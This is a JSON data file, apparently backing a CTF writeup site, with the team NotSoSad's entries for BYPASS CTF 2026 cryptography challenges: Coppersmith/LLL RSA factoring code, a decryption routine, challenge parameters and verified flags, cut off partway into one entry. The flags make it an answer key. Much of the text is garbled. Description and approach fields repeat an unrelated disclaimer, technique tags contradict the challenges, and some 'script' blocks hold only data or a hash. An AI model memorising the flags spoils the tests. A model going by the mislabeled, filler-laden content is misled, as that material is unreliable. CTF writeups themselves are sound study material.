      "A. Challenge Recovery Summary: Other CTF conversations are not included in this recovery batch: their full solving records are not present in this thread.",
      "1. Half a key: Points: 150 Author: Jack Sparrow",
      "Challenge Description: > A courier's keybox uses RSA-1024 to wrap a radio key. During a supply raid you recovered the public modulus, the public exponent, the wrapped (encrypted) key material,",
      "Solution: #### Challenge Overview The challenge combines partial disclosure of an RSA prime with symmetric encryption. Given the upper bits of prime `p` and the RSA modulus `N = pq"
    ],
    "codeSnippet": "from sympy import Matrix, Poly, symbols, gcd\nN=69222243016175957101543187920208475243958492932826462965740547978978324690143676716545102387905289145046843242080269259776070129671004195508303497828854944413324704343284232305479702860805172836950510856780871699912799637500765037572742788928344957978688906024347940808717853263258394520221376233257591146087\na=7212671156148854390667666473692023028287141217499783485378228203843011996401424340187910658974180568346737666824415317305525779502885529739986484802355200\nX=2**200\nprint('bits',N.bit_length(),a.bit_length(), 'alignment',a%X, flush=True)\nfrom math import comb\nm=4;t=4;n=m+t\nrows=[]\nfor i in range(m):\n rows.append([N**(m-i)*comb(i,j)*a**(i-j)*X**j if j<=i else 0 for j in range(n)])\nfor k in range(t):\n rows.append([comb(m,j-k)*a**(m-(j-k))*X**j if k<=j<=k+m else 0 for j in range(n)])\nprint('lll',flush=True)\nimport sympy.polys.matrices.lll as lllmod\nlllmod.mfloor=lambda x: x.numerator//x.denominator\nB=Matrix(rows).lll()\nprint('lll done',flush=True)\nx=symbols('x')\nfor row in B.tolist():\n poly=Poly(sum(int(c//X**i)*x**i for i,c in enumerate(row)),x)\n print('roots',flush=True)\n for r in poly.ground_roots():\n  p=a+int(r)\n  if 1<p<N and N%p==0:\n   q=N//p\n   d=pow(65537,-1,(p-1)*(q-1))\n   print('p=',p,'q=',q,'d=',d,'x=',r,sep='\\n')\n   c=int('d43f54a229109eba13cf5298069df68fb4ddd9bb4cefe4030c74068f87f98c74f28ef4c527e8ede572b276310a',16)\n   v=pow(c,d,N); print(v.to_bytes((v.bit_length()+7)//8,'big'))\n   quit()",
    "takeaway": "The description, exact input parameters, commands, code excerpts, terminal outputs and flag above were recovered from the available solving conversation. The attachment corroborates the factorization but does not provide the successful flag decryption.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Cryptography inputs"
      },
      {
        "label": "AES-GCM",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "Lattice / LLL",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Half a Key"
      }
    ],
    "markdown": "# Half a Key\n\n- **Team:** NotSoSad\n- **Category:** Cryptography\n- **Points:** 150\n- **Difficulty:** Hard\n- **Techniques:** AES-GCM, Lattice / LLL, Coppersmith, RSA\n\n## Challenge Description\n> Other CTF conversations are not included in this recovery batch: their full solving records are not present in this thread. Their solutions should be consolidated separately, not i\n\n## Artifact / Resource Link\n- **Repository Folder:** [artifacts/Cryptography/Half a key/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Cryptography/Half%20a%20key)\n- **Key Artifacts:** `cipher_recovered.json`, `cipher_search.log`, `identify_cipher.py`, `leak.json`, `recover_rsa.py`\n\n## Challenge Overview & Key Insight\nOther CTF conversations are not included in this recovery batch: their full solving records are not present in this thread. Their solutions should be consolidated separately, not inferred from challenge names or incomplete conversation summaries.\n\n**Recon & Observations:** Other CTF conversations are not included in this recovery batch: their full solving records are not present in this thread. Their solutions should be consolidated separately, not inferred from challenge names or incomplete conversation summaries.\n\n## Step-by-Step Approach / Exploit / Math\nOther CTF conversations are not included in this recovery batch: their full solving records are not present in this thread. Their solutions should be consolidated separately, not inferred from challenge names or incomplete conversation summaries.\n\n1. BYPASS CTF 2026 — Recovered Technical Writeups: Online Round Recovery scope: this conversation and its accompanying transcript\n2. A. Challenge Recovery Summary: Other CTF conversations are not included in this recovery batch: their full solving records are not present in this thread.\n3. 1. Half a key: Points: 150 Author: Jack Sparrow\n4. Challenge Description: > A courier's keybox uses RSA-1024 to wrap a radio key. During a supply raid you recovered the public modulus, the public exponent, the wrapped (encrypted) key material,\n5. Solution: #### Challenge Overview The challenge combines partial disclosure of an RSA prime with symmetric encryption. Given the upper bits of prime `p` and the RSA modulus `N = pq\n\n## Key Commands / Script\n```python\nfrom sympy import Matrix, Poly, symbols, gcd\nN=69222243016175957101543187920208475243958492932826462965740547978978324690143676716545102387905289145046843242080269259776070129671004195508303497828854944413324704343284232305479702860805172836950510856780871699912799637500765037572742788928344957978688906024347940808717853263258394520221376233257591146087\na=7212671156148854390667666473692023028287141217499783485378228203843011996401424340187910658974180568346737666824415317305525779502885529739986484802355200\nX=2**200\nprint('bits',N.bit_length(),a.bit_length(), 'alignment',a%X, flush=True)\nfrom math import comb\nm=4;t=4;n=m+t\nrows=[]\nfor i in range(m):\n rows.append([N**(m-i)*comb(i,j)*a**(i-j)*X**j if j<=i else 0 for j in range(n)])\nfor k in range(t):\n rows.append([comb(m,j-k)*a**(m-(j-k))*X**j if k<=j<=k+m else 0 for j in range(n)])\nprint('lll',flush=True)\nimport sympy.polys.matrices.lll as lllmod\nlllmod.mfloor=lambda x: x.numerator//x.denominator\nB=Matrix(rows).lll()\nprint('lll done',flush=True)\nx=symbols('x')\nfor row in B.tolist():\n poly=Poly(sum(int(c//X**i)*x**i for i,c in enumerate(row)),x)\n print('roots',flush=True)\n for r in poly.ground_roots():\n  p=a+int(r)\n  if 1<p<N and N%p==0:\n   q=N//p\n   d=pow(65537,-1,(p-1)*(q-1))\n   print('p=',p,'q=',q,'d=',d,'x=',r,sep='\\n')\n   c=int('d43f54a229109eba13cf5298069df68fb4ddd9bb4cefe4030c74068f87f98c74f28ef4c527e8ede572b276310a',16)\n   v=pow(c,d,N); print(v.to_bytes((v.bit_length()+7)//8,'big'))\n   quit()\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{c0ppersm1th_sees_th3_h4lf_y0u_h1d}\n```\n\n## Takeaway\nThe description, exact input parameters, commands, code excerpts, terminal outputs and flag above were recovered from the available solving conversation. The attachment corroborates the factorization but does not provide the successful flag decryption.\n",
    "artifactUrl": "https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Cryptography/Half%20a%20key",
    "artifactLabel": "artifacts/Cryptography/Half a key/",
    "artifactFiles": [
      "cipher_recovered.json",
      "cipher_search.log",
      "identify_cipher.py",
      "leak.json",
      "recover_rsa.py"
    ]
  },
  {
    "id": "cryptography-marlene-s-ledger",
    "slug": "marlene-s-ledger",
    "title": "Marlene's Ledger",
    "category": "Cryptography",
    "points": 100,
    "difficulty": "easy",
    "flag": "BYPASS_CTF{m3rcy_w45_n3v3r_4_num83r}",
    "techniques": [
      "RSA",
      "GF(2) / Linear Algebra",
      "RANSAC",
      "PCAP / Network"
    ],
    "summary": "A Firefly researcher left Marlene a notebook filled with field measurements and partially damaged mathematical records. Some observations are consistent while others seem to have",
    "objective": "A Firefly researcher left Marlene a notebook filled with field measurements and partially damaged mathematical records. Some observations are consistent while others seem to have been deliberately obscured. The last note was protected by the results of the earlier experiments, leaving its contents hidden after the laboratory was abandoned.",
    "triage": "Analyzed provided Cryptography artifacts.",
    "approach": "#### Challenge Overview The challenge is a sequential chain of 1 calibration stage plus 23 mathematical/cryptographic field notes guarding a 24th final page containing the flag. Every page is encrypted with a keystream derived from the exact canonical answer of the preceding record. Because each decrypted page is validated against its declared SHA-256 digest before advancing, any error immediately halts the chain and every solved step is cryptographically verified.",
    "keySteps": [
      "BYPASS CTF 2026 (Online Round) — Recovered Technical Writeups: > Documentation Scope: Recovered strictly from the available conversation history, solver scripts, and recorded terminal outputs.",
      "1. Marlene's Ledger: - Author: `jasuskixd` - Points: `100` - Category: Cryptography (not explicitly labeled in the prompt; inferred from challenge content)",
      "Challenge Description: > A Firefly researcher left Marlene a notebook filled with field measurements and partially damaged mathematical records. Some observations are consistent while others se",
      "Solution: #### Challenge Overview The challenge is a sequential chain of 1 calibration stage plus 23 mathematical/cryptographic field notes guarding a 24th final page containing th",
      "... sequentially through ...: ``` #### Result Flag: `BYPASS_CTF{m3rcy_w45_n3v3r_4_num83r}`"
    ],
    "codeSnippet": "import json, hashlib, hmac, base64, zlib, struct\n\ndef decrypt_page(n, prev_answer, data, salt_bytes):\n    page = data['notebook']['pages'][n - 1]\n    assert page['number'] == n\n    key = hashlib.sha256(prev_answer.encode('utf-8') + salt_bytes).digest()\n    ct = base64.b64decode(page['body'])\n    ks = bytearray()\n    c = 0\n    while len(ks) < len(ct):\n        ks.extend(hmac.new(key, struct.pack('>HI', n, c), hashlib.sha256).digest())\n        c += 1\n    pt_comp = bytes(a ^ b for a, b in zip(ct, ks))\n    pt = zlib.decompress(pt_comp)\n    assert hashlib.sha256(pt).hexdigest() == page['sha256']\n    return pt.decode('utf-8')",
    "takeaway": "The following items are not available in the recovered conversation/environment and should be verified or supplied manually if needed for the final team submission: 1.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Cryptography inputs"
      },
      {
        "label": "RSA",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "GF(2) / Linear Algebra",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Marlene's Ledger"
      }
    ],
    "markdown": "# Marlene's Ledger\n\n- **Team:** NotSoSad\n- **Category:** Cryptography\n- **Points:** 100\n- **Difficulty:** Easy\n- **Techniques:** RSA, GF(2) / Linear Algebra, RANSAC, PCAP / Network\n\n## Challenge Description\n> A Firefly researcher left Marlene a notebook filled with field measurements and partially damaged mathematical records. Some observations are consistent while others seem to have\n\n## Artifact / Resource Link\n- **Repository Folder:** [artifacts/Cryptography/marlene's ledger/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Cryptography/marlene%27s%20ledger)\n- **Key Artifacts:** `Marlenes_Ledger.json`, `repair_ledger.py`\n\n## Challenge Overview & Key Insight\nA Firefly researcher left Marlene a notebook filled with field measurements and partially damaged mathematical records. Some observations are consistent while others seem to have been deliberately obscured. The last note was protected by the results of the earlier experiments, leaving its contents hidden after the laboratory was abandoned.\n\n**Recon & Observations:** Analyzed provided Cryptography artifacts.\n\n## Step-by-Step Approach / Exploit / Math\n#### Challenge Overview The challenge is a sequential chain of 1 calibration stage plus 23 mathematical/cryptographic field notes guarding a 24th final page containing the flag. Every page is encrypted with a keystream derived from the exact canonical answer of the preceding record. Because each decrypted page is validated against its declared SHA-256 digest before advancing, any error immediately halts the chain and every solved step is cryptographically verified.\n\n1. BYPASS CTF 2026 (Online Round) — Recovered Technical Writeups: > Documentation Scope: Recovered strictly from the available conversation history, solver scripts, and recorded terminal outputs.\n2. 1. Marlene's Ledger: - Author: `jasuskixd` - Points: `100` - Category: Cryptography (not explicitly labeled in the prompt; inferred from challenge content)\n3. Challenge Description: > A Firefly researcher left Marlene a notebook filled with field measurements and partially damaged mathematical records. Some observations are consistent while others se\n4. Solution: #### Challenge Overview The challenge is a sequential chain of 1 calibration stage plus 23 mathematical/cryptographic field notes guarding a 24th final page containing th\n5. ... sequentially through ...: ``` #### Result Flag: `BYPASS_CTF{m3rcy_w45_n3v3r_4_num83r}`\n\n## Key Commands / Script\n```python\nimport json, hashlib, hmac, base64, zlib, struct\n\ndef decrypt_page(n, prev_answer, data, salt_bytes):\n    page = data['notebook']['pages'][n - 1]\n    assert page['number'] == n\n    key = hashlib.sha256(prev_answer.encode('utf-8') + salt_bytes).digest()\n    ct = base64.b64decode(page['body'])\n    ks = bytearray()\n    c = 0\n    while len(ks) < len(ct):\n        ks.extend(hmac.new(key, struct.pack('>HI', n, c), hashlib.sha256).digest())\n        c += 1\n    pt_comp = bytes(a ^ b for a, b in zip(ct, ks))\n    pt = zlib.decompress(pt_comp)\n    assert hashlib.sha256(pt).hexdigest() == page['sha256']\n    return pt.decode('utf-8')\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{m3rcy_w45_n3v3r_4_num83r}\n```\n\n## Takeaway\nThe following items are not available in the recovered conversation/environment and should be verified or supplied manually if needed for the final team submission: 1.\n",
    "artifactUrl": "https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Cryptography/marlene%27s%20ledger",
    "artifactLabel": "artifacts/Cryptography/marlene's ledger/",
    "artifactFiles": [
      "Marlenes_Ledger.json",
      "repair_ledger.py"
    ]
  },
  {
    "id": "cryptography-number-station",
    "slug": "number-station",
    "title": "Number Station",
    "category": "Cryptography",
    "points": 200,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{sm00th_ord3rs_sp1ll_th3_wh0le_s3cr3t}",
    "techniques": [
      "RSA",
      "Heap / ROP Pwn"
    ],
    "summary": "An old transmitter still broadcasts on a dead frequency. Every cycle it repeats the same three numbers and a burst of static: a modulus, a generator, and a public value from a Di",
    "objective": "An old transmitter still broadcasts on a dead frequency. Every cycle it repeats the same three numbers and a burst of static: a modulus, a generator, and a public value from a Diffie-Hellman exchange nobody ever finished. Whoever set up that beacon never rotated the modulus. Whoever picked it never checked what it was made of. > > Find the private value behind the public one. The static decodes with it.",
    "triage": "An old transmitter still broadcasts on a dead frequency. Every cycle it repeats the same three numbers and a burst of static: a modulus, a generator, and a public value from a Diffie-Hellman exchange nobody ever finished. Whoever set up that beacon never rotated the modulus. Whoever picked it never checked what it was made of. > > Find the private value behind the public one. The static decodes with it.",
    "approach": "#### Challenge Overview This challenge uses a weak Diffie–Hellman configuration. Given a prime modulus `p`, generator `g`, and public value `A`, the objective is to recover the private exponent `a` satisfying `g^a ≡ A (mod p)`, then use it to decrypt the flag. The original solution reports successful recovery using the Pohlig–Hellman discrete logarithm algorithm, followed by SHA-256-based key derivation and AES-128-CTR decryption.",
    "keySteps": [
      "number station: Points: 200 Author: Jack Sparrow Category: Cryptography — Discrete Logarithm / Diffie–Hellman",
      "Challenge Description: > An old transmitter still broadcasts on a dead frequency. Every cycle it repeats the same three numbers and a burst of static: a modulus, a generator, and a public value",
      "Solution: #### Challenge Overview This challenge uses a weak Diffie–Hellman configuration. Given a prime modulus `p`, generator `g`, and public value `A`, the objective is to recov"
    ],
    "codeSnippet": "{\n  \"p\": 60318045121614546593021883313670108271157273163644184521633933675026858969899505377780765944262144602742253929362598566489320461597691684005270862278069288699,\n  \"g\": 2,\n  \"A\": 49789990698175047260201700301668023410387965614621160643426675111883325144751157675358586591427310260710809775781824459573802839794132244606992685191479866225,\n  \"flag_ciphertext\": \"277587599634f885b30e094967d0cf4595dc4161b0f2a7ee52583857e2722e03c6ad883f9a39bc5636bc20b25490ab90\"\n}",
    "takeaway": "#### Challenge Overview This challenge uses a weak Diffie–Hellman configuration. Given a prime modulus `p`, generator `g`, and public value `A`, the objective is to recover the private exponent `a` satisfying `g^a ≡ A (mod p)`, then use it to decrypt the...",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Cryptography inputs"
      },
      {
        "label": "RSA",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "Heap / ROP Pwn",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Number Station"
      }
    ],
    "markdown": "# Number Station\n\n- **Team:** NotSoSad\n- **Category:** Cryptography\n- **Points:** 200\n- **Difficulty:** Hard\n- **Techniques:** RSA, Heap / ROP Pwn\n\n## Challenge Description\n> An old transmitter still broadcasts on a dead frequency. Every cycle it repeats the same three numbers and a burst of static: a modulus, a generator, and a public value from a Di\n\n## Artifact / Resource Link\n- **Repository Folder:** [artifacts/Cryptography/number station/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Cryptography/number%20station)\n- **Key Artifacts:** `beacon.json`, `reconstruction-results.json`, `solve.py`, `solver-output.txt`\n\n## Challenge Overview & Key Insight\nAn old transmitter still broadcasts on a dead frequency. Every cycle it repeats the same three numbers and a burst of static: a modulus, a generator, and a public value from a Diffie-Hellman exchange nobody ever finished. Whoever set up that beacon never rotated the modulus. Whoever picked it never checked what it was made of. > > Find the private value behind the public one. The static decodes with it.\n\n**Recon & Observations:** An old transmitter still broadcasts on a dead frequency. Every cycle it repeats the same three numbers and a burst of static: a modulus, a generator, and a public value from a Diffie-Hellman exchange nobody ever finished. Whoever set up that beacon never rotated the modulus. Whoever picked it never checked what it was made of. > > Find the private value behind the public one. The static decodes with it.\n\n## Step-by-Step Approach / Exploit / Math\n#### Challenge Overview This challenge uses a weak Diffie–Hellman configuration. Given a prime modulus `p`, generator `g`, and public value `A`, the objective is to recover the private exponent `a` satisfying `g^a ≡ A (mod p)`, then use it to decrypt the flag. The original solution reports successful recovery using the Pohlig–Hellman discrete logarithm algorithm, followed by SHA-256-based key derivation and AES-128-CTR decryption.\n\n1. number station: Points: 200 Author: Jack Sparrow Category: Cryptography — Discrete Logarithm / Diffie–Hellman\n2. Challenge Description: > An old transmitter still broadcasts on a dead frequency. Every cycle it repeats the same three numbers and a burst of static: a modulus, a generator, and a public value\n3. Solution: #### Challenge Overview This challenge uses a weak Diffie–Hellman configuration. Given a prime modulus `p`, generator `g`, and public value `A`, the objective is to recov\n\n## Key Commands / Script\n```python\n{\n  \"p\": 60318045121614546593021883313670108271157273163644184521633933675026858969899505377780765944262144602742253929362598566489320461597691684005270862278069288699,\n  \"g\": 2,\n  \"A\": 49789990698175047260201700301668023410387965614621160643426675111883325144751157675358586591427310260710809775781824459573802839794132244606992685191479866225,\n  \"flag_ciphertext\": \"277587599634f885b30e094967d0cf4595dc4161b0f2a7ee52583857e2722e03c6ad883f9a39bc5636bc20b25490ab90\"\n}\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{sm00th_ord3rs_sp1ll_th3_wh0le_s3cr3t}\n```\n\n## Takeaway\n#### Challenge Overview This challenge uses a weak Diffie–Hellman configuration. Given a prime modulus `p`, generator `g`, and public value `A`, the objective is to recover the private exponent `a` satisfying `g^a ≡ A (mod p)`, then use it to decrypt the...\n",
    "artifactUrl": "https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Cryptography/number%20station",
    "artifactLabel": "artifacts/Cryptography/number station/",
    "artifactFiles": [
      "beacon.json",
      "reconstruction-results.json",
      "solve.py",
      "solver-output.txt"
    ]
  },
  {
    "id": "cryptography-obsidian-lattice",
    "slug": "obsidian-lattice",
    "title": "Obsidian Lattice",
    "category": "Cryptography",
    "points": 200,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{obsidian_lattice_585116ffe1087faf5185db9c00b2f23a}",
    "techniques": [
      "Lattice / LLL",
      "RSA",
      "GF(2) / Linear Algebra",
      "Reed-Solomon / ECC"
    ],
    "summary": "Obsidian Lattice > Points: 200 > Author: jasuskixd > > The Fireflies concealed the results of a failed expedition in the records of an isolated research facility. Years later, th",
    "objective": "Obsidian Lattice > Points: 200 > Author: jasuskixd > > The Fireflies concealed the results of a failed expedition in the records of an isolated research facility. Years later, the archive has resurfaced. > > Flag format: `BYPASS_CTF{...}` Provided Resources: - `Obsidian_Lattice.zip` (946 KB; uploaded as `media_1798378753569_2c312f86.zip`) - Contains `Obsidian_Lattice.json` (1,704,484 bytes, SHA-256:...",
    "triage": "Analyzed provided Cryptography artifacts.",
    "approach": "#### Challenge Overview `Obsidian_Lattice.json` encodes a 55-entry chained encrypted archive (`archive.entries`, 1-based sequence numbers `1..55`). Each entry is encrypted using a stream cipher keyed by the domain tag `\"OL\"`, the big-endian 32-bit sequence number, and the previous entry's plaintext output, then compressed with `zlib`. The challenge proceeds in two major phases: 1.",
    "keySteps": [
      "Challenge Description: > Obsidian Lattice > Points: 200 > Author: jasuskixd > > The Fireflies concealed the results of a failed expedition in the records of an isolated research facility. Years",
      "Solution: #### Challenge Overview `Obsidian_Lattice.json` encodes a 55-entry chained encrypted archive (`archive.entries`, 1-based sequence numbers `1..55`). Each entry is encrypte",
      "C. Missing Information: 1. Official challenge category: The challenge prompt listed the title (`Obsidian Lattice`), points (`200`), author (`jasuskixd`), and description, but did not state the o"
    ],
    "codeSnippet": "Stream 0:\n     S(x) = [18030, 35466, 38278, 33672, 33913, 28522, 30318, 30332, 35192, 26747]\n     R(x) = [41376, 34107, 44339, 52532, 45296, 61381, 20797, 29912, 47508, 42420, 62227, 15355, 64378, 36321, 55772, 25739, 39897, 5662, 63399]\n   Stream 1:\n     S(x) = [242, 24519, 49615, 53021, 22170, 13739, 52687, 2047, 40799, 3073]\n     R(x) = [13721, 444, 59069, 21883, 44588, 57015, 7552, 11333, 26475, 41596, 65325, 48857, 7525, 22456, 27518, 38142, 32571, 18735, 15519]",
    "takeaway": "1. Official challenge category: The challenge prompt listed the title (`Obsidian Lattice`), points (`200`), author (`jasuskixd`), and description, but did not state the official CTF category label. 2.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Cryptography inputs"
      },
      {
        "label": "Lattice / LLL",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "RSA",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Obsidian Lattice"
      }
    ],
    "markdown": "# Obsidian Lattice\n\n- **Team:** NotSoSad\n- **Category:** Cryptography\n- **Points:** 200\n- **Difficulty:** Hard\n- **Techniques:** Lattice / LLL, RSA, GF(2) / Linear Algebra, Reed-Solomon / ECC\n\n## Challenge Description\n> Obsidian Lattice > Points: 200 > Author: jasuskixd > > The Fireflies concealed the results of a failed expedition in the records of an isolated research facility. Years later, th\n\n## Artifact / Resource Link\n- **Repository Folder:** [artifacts/Cryptography/obisidian lattice/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Cryptography/obisidian%20lattice)\n- **Key Artifacts:** `Obsidian_Lattice.json`, `solver-output.txt`\n\n## Challenge Overview & Key Insight\nObsidian Lattice > Points: 200 > Author: jasuskixd > > The Fireflies concealed the results of a failed expedition in the records of an isolated research facility. Years later, the archive has resurfaced. > > Flag format: `BYPASS_CTF{...}` Provided Resources: - `Obsidian_Lattice.zip` (946 KB; uploaded as `media_1798378753569_2c312f86.zip`) - Contains `Obsidian_Lattice.json` (1,704,484 bytes, SHA-256:...\n\n**Recon & Observations:** Analyzed provided Cryptography artifacts.\n\n## Step-by-Step Approach / Exploit / Math\n#### Challenge Overview `Obsidian_Lattice.json` encodes a 55-entry chained encrypted archive (`archive.entries`, 1-based sequence numbers `1..55`). Each entry is encrypted using a stream cipher keyed by the domain tag `\"OL\"`, the big-endian 32-bit sequence number, and the previous entry's plaintext output, then compressed with `zlib`. The challenge proceeds in two major phases: 1.\n\n1. Challenge Description: > Obsidian Lattice > Points: 200 > Author: jasuskixd > > The Fireflies concealed the results of a failed expedition in the records of an isolated research facility. Years\n2. Solution: #### Challenge Overview `Obsidian_Lattice.json` encodes a 55-entry chained encrypted archive (`archive.entries`, 1-based sequence numbers `1..55`). Each entry is encrypte\n3. C. Missing Information: 1. Official challenge category: The challenge prompt listed the title (`Obsidian Lattice`), points (`200`), author (`jasuskixd`), and description, but did not state the o\n\n## Key Commands / Script\n```python\nStream 0:\n     S(x) = [18030, 35466, 38278, 33672, 33913, 28522, 30318, 30332, 35192, 26747]\n     R(x) = [41376, 34107, 44339, 52532, 45296, 61381, 20797, 29912, 47508, 42420, 62227, 15355, 64378, 36321, 55772, 25739, 39897, 5662, 63399]\n   Stream 1:\n     S(x) = [242, 24519, 49615, 53021, 22170, 13739, 52687, 2047, 40799, 3073]\n     R(x) = [13721, 444, 59069, 21883, 44588, 57015, 7552, 11333, 26475, 41596, 65325, 48857, 7525, 22456, 27518, 38142, 32571, 18735, 15519]\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{obsidian_lattice_585116ffe1087faf5185db9c00b2f23a}\n```\n\n## Takeaway\n1. Official challenge category: The challenge prompt listed the title (`Obsidian Lattice`), points (`200`), author (`jasuskixd`), and description, but did not state the official CTF category label. 2.\n",
    "artifactUrl": "https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Cryptography/obisidian%20lattice",
    "artifactLabel": "artifacts/Cryptography/obisidian lattice/",
    "artifactFiles": [
      "Obsidian_Lattice.json",
      "solver-output.txt"
    ]
  },
  {
    "id": "cryptography-palimpsest",
    "slug": "palimpsest",
    "title": "Palimpsest",
    "category": "Cryptography",
    "points": 150,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{the_quill_remembers_which_way_it_last_turned}",
    "techniques": [
      "AES-GCM",
      "RSA",
      "ELF / Binary RE",
      "Heap / ROP Pwn"
    ],
    "summary": "This recovery covers the identifiable solved challenge in the PALIMPSEST conversation. Other conversations are separate recovery batches and are not represented as solved here with",
    "objective": "This recovery covers the identifiable solved challenge in the PALIMPSEST conversation. Other conversations are separate recovery batches and are not represented as solved here without attributable evidence. The category is inferred from the challenge's cryptographic mechanism; the original platform category label and official challenge ordering are unavailable. Numbering is local to this document.",
    "triage": "This recovery covers the identifiable solved challenge in the PALIMPSEST conversation. Other conversations are separate recovery batches and are not represented as solved here without attributable evidence. The category is inferred from the challenge's cryptographic mechanism; the original platform category label and official challenge ordering are unavailable. Numbering is local to this document.",
    "approach": "This recovery covers the identifiable solved challenge in the PALIMPSEST conversation. Other conversations are separate recovery batches and are not represented as solved here without attributable evidence. The category is inferred from the challenge's cryptographic mechanism; the original platform category label and official challenge ordering are unavailable. Numbering is local to this document. The previous year's official writeup was consulted for its presentation structure only.",
    "keySteps": [
      "A. Challenge Recovery Summary: This recovery covers the identifiable solved challenge in the PALIMPSEST conversation.",
      "Challenge Description: > An old field cipher machine turned up in an archive, together with a stack of its traffic. The wiring diagram survived in full — but the page of the manual that describ",
      "Solution: #### Challenge Overview PALIMPSEST is a stateful wheel-cipher reconstruction challenge. The machine's public wiring was supplied, but its wheel-stepping algorithm was mis",
      "C. Missing Information: The historical conversation and supplied result were preserved without accessing or modifying live challenge infrastructure, re-solving the challenge, or inventing missin",
      "D. Documentation Status: Solved — Partial Documentation. The flag and successful mechanism are documented, but complete executable reproducibility requires the original files, script, and authent"
    ],
    "codeSnippet": "cf5a01829d3798f5aa400ffe779433dd11a128ddff99298025cd948fa9ddac7d",
    "takeaway": "Solved — Partial Documentation. The flag and successful mechanism are documented, but complete executable reproducibility requires the original files, script, and authentication parameters.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Cryptography inputs"
      },
      {
        "label": "AES-GCM",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "RSA",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Palimpsest"
      }
    ],
    "markdown": "# Palimpsest\n\n- **Team:** NotSoSad\n- **Category:** Cryptography\n- **Points:** 150\n- **Difficulty:** Hard\n- **Techniques:** AES-GCM, RSA, ELF / Binary RE, Heap / ROP Pwn\n\n## Challenge Description\n> This recovery covers the identifiable solved challenge in the PALIMPSEST conversation. Other conversations are separate recovery batches and are not represented as solved here with\n\n## Artifact / Resource Link\n- **Repository Folder:** [artifacts/Cryptography/palimpsest/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Cryptography/palimpsest)\n- **Key Artifacts:** `final.json`, `flag.enc`, `machine.json`, `palimpsest.zip`, `palimpsest_replay.py`\n\n## Challenge Overview & Key Insight\nThis recovery covers the identifiable solved challenge in the PALIMPSEST conversation. Other conversations are separate recovery batches and are not represented as solved here without attributable evidence. The category is inferred from the challenge's cryptographic mechanism; the original platform category label and official challenge ordering are unavailable. Numbering is local to this document.\n\n**Recon & Observations:** This recovery covers the identifiable solved challenge in the PALIMPSEST conversation. Other conversations are separate recovery batches and are not represented as solved here without attributable evidence. The category is inferred from the challenge's cryptographic mechanism; the original platform category label and official challenge ordering are unavailable. Numbering is local to this document.\n\n## Step-by-Step Approach / Exploit / Math\nThis recovery covers the identifiable solved challenge in the PALIMPSEST conversation. Other conversations are separate recovery batches and are not represented as solved here without attributable evidence. The category is inferred from the challenge's cryptographic mechanism; the original platform category label and official challenge ordering are unavailable. Numbering is local to this document. The previous year's official writeup was consulted for its presentation structure only.\n\n1. A. Challenge Recovery Summary: This recovery covers the identifiable solved challenge in the PALIMPSEST conversation.\n2. Challenge Description: > An old field cipher machine turned up in an archive, together with a stack of its traffic. The wiring diagram survived in full — but the page of the manual that describ\n3. Solution: #### Challenge Overview PALIMPSEST is a stateful wheel-cipher reconstruction challenge. The machine's public wiring was supplied, but its wheel-stepping algorithm was mis\n4. C. Missing Information: The historical conversation and supplied result were preserved without accessing or modifying live challenge infrastructure, re-solving the challenge, or inventing missin\n5. D. Documentation Status: Solved — Partial Documentation. The flag and successful mechanism are documented, but complete executable reproducibility requires the original files, script, and authent\n\n## Key Commands / Script\n```python\ncf5a01829d3798f5aa400ffe779433dd11a128ddff99298025cd948fa9ddac7d\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{the_quill_remembers_which_way_it_last_turned}\n```\n\n## Takeaway\nSolved — Partial Documentation. The flag and successful mechanism are documented, but complete executable reproducibility requires the original files, script, and authentication parameters.\n",
    "artifactUrl": "https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Cryptography/palimpsest",
    "artifactLabel": "artifacts/Cryptography/palimpsest/",
    "artifactFiles": [
      "final.json",
      "flag.enc",
      "machine.json",
      "palimpsest.zip",
      "palimpsest_replay.py"
    ]
  },
  {
    "id": "cryptography-salt-lake-cipher",
    "slug": "salt-lake-cipher",
    "title": "Salt Lake Cipher",
    "category": "Cryptography",
    "points": 150,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{7h3_7ru7h_5urv1v35_7h3_f1r3}",
    "techniques": [
      "AES-GCM",
      "Lattice / LLL",
      "RSA",
      "GF(2) / Linear Algebra"
    ],
    "summary": "Salt Lake Cipher > 150 > Author: jasuskixd > > In the final days of the Firefly hospital, a researcher concealed a confidential report inside an unusual laboratory notebook. The",
